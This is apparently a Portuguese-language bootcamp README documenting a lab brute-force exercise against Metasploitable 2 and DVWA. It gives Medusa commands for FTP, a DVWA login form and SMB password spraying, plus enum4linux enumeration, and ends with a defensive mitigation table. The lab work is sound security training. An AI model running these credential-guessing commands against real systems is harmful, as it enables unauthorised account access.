# ataque_brute_force_dio
resolução do desfio de ataque de brute force da DIO
# 🛡️ Simulação de Ataques de Força Bruta com Medusa e Análise Defensiva

> **Aviso Legal (Disclaimer):** Este projeto foi desenvolvido exclusivamente para fins educacionais em um ambiente de laboratório isolado (Host-Only). Nunca execute técnicas de intrusão em sistemas sem autorização explícita.

## 📋 Sobre o Projeto
Este repositório documenta a execução prática de testes de intrusão focados em quebra de credenciais utilizando a ferramenta **Medusa** no Kali Linux contra o ambiente intencionalmente vulnerável **Metasploitable 2**. O objetivo é compreender a mecânica dos ataques e propor medidas eficazes de mitigação.

## 🏗️ Arquitetura do Laboratório
* **Hypervisor:** Oracle VM VirtualBox (Rede Interna / Host-Only `192.168.56.0/24`)
* **Máquina Atacante:** Kali Linux (`192.168.56.102`)
* **Máquina Alvo:** Metasploitable 2 (`192.168.56.101`)

---

## 🚀 Cenários Executados

### 1. Força Bruta em FTP (Porta 21)
* **Objetivo:** Identificar credenciais válidas no serviço `vsftpd`.
* **Comando executado:**
  ```bash
  medusa -h 192.168.56.101 -U usuarios.txt -P senhas.txt -M ftp -t 4
  ```
* **Resultado:** Credencial descoberta (`msfadmin:msfadmin`) e acesso validado via cliente `ftp`.
* *[Opcional: Insira aqui um print do terminal]*

### 2. Automação em Formulário Web (DVWA)
* **Objetivo:** Automatizar tentativas de login via método `GET` no módulo *Brute Force* (nível *Low*).
* **Comando executado:**
  ```bash
  medusa -h 192.168.56.101 -u admin -P senhas.txt -M web-form -m FORM:"/dvwa/vulnerabilities/brute/" -m DENY-SIGNAL:"Username and/or password incorrect." -m FORM-DATA:"get?username=&password=&Login=Login" -m HEADER:"Cookie: PHPSESSID=[SEU_COOKIE]; security=low"
  ```
* **Resultado:** Senha `password` identificada e sessão autenticada no navegador.

### 3. Enumeração e Password Spraying em SMB (Porta 445)
* **Objetivo:** Enumerar usuários válidos e testar uma única senha comum para evitar bloqueio de contas.
* **Comandos executados:**
  ```bash
  enum4linux -U 192.168.56.101
  medusa -h 192.168.56.101 -U usuarios.txt -p service -M smbnt -t 2
  ```
* **Resultado:** Acesso validado aos compartilhamentos com `smbclient -L //192.168.56.101 -U service`.

---

## 🛡️ Mitigações e Defesa (Blue Team)

| Vetor de Ataque | Falha Explorada | Contramedida Recomendada |
| :--- | :--- | :--- |
| **Autenticação Geral** | Senhas fracas e previsíveis. | Política de senhas fortes (mín. 12 caracteres) + **MFA**. |
| **Serviço FTP** | Tráfego em texto claro e tentativas ilimitadas. | Migrar para **SFTP** e configurar bloqueio dinâmico com **Fail2Ban**. |
| **Aplicação Web** | Ausência de controle de taxa de requisições. | Implementar **Rate Limiting**, **CAPTCHA** e regras de **WAF**. |
| **Protocolo SMB** | Enumeração anônima (*Null Session*). | Configurar `restrict anonymous = 2` no `smb.conf` e ativar bloqueio por tentativas falhas. |

## 📚 Lições Aprendidas
Antes de começar o ataque cria-se listas com usuários mais comuns ou ainda usa listas prontas.
Nota-se que ainda hoje muitos usuários ainda usam senhas fracas como 1234 data de aniversário entre outras.
A importância de implementar sistemas que mitiguem as tentativas de testes de senhas, bem como ativar outras formas de verificação de acesso ao sistema.
A analise dos logs também são importantes, para que se verifique quem e quando foi a tentativa de acesso não autorizado.
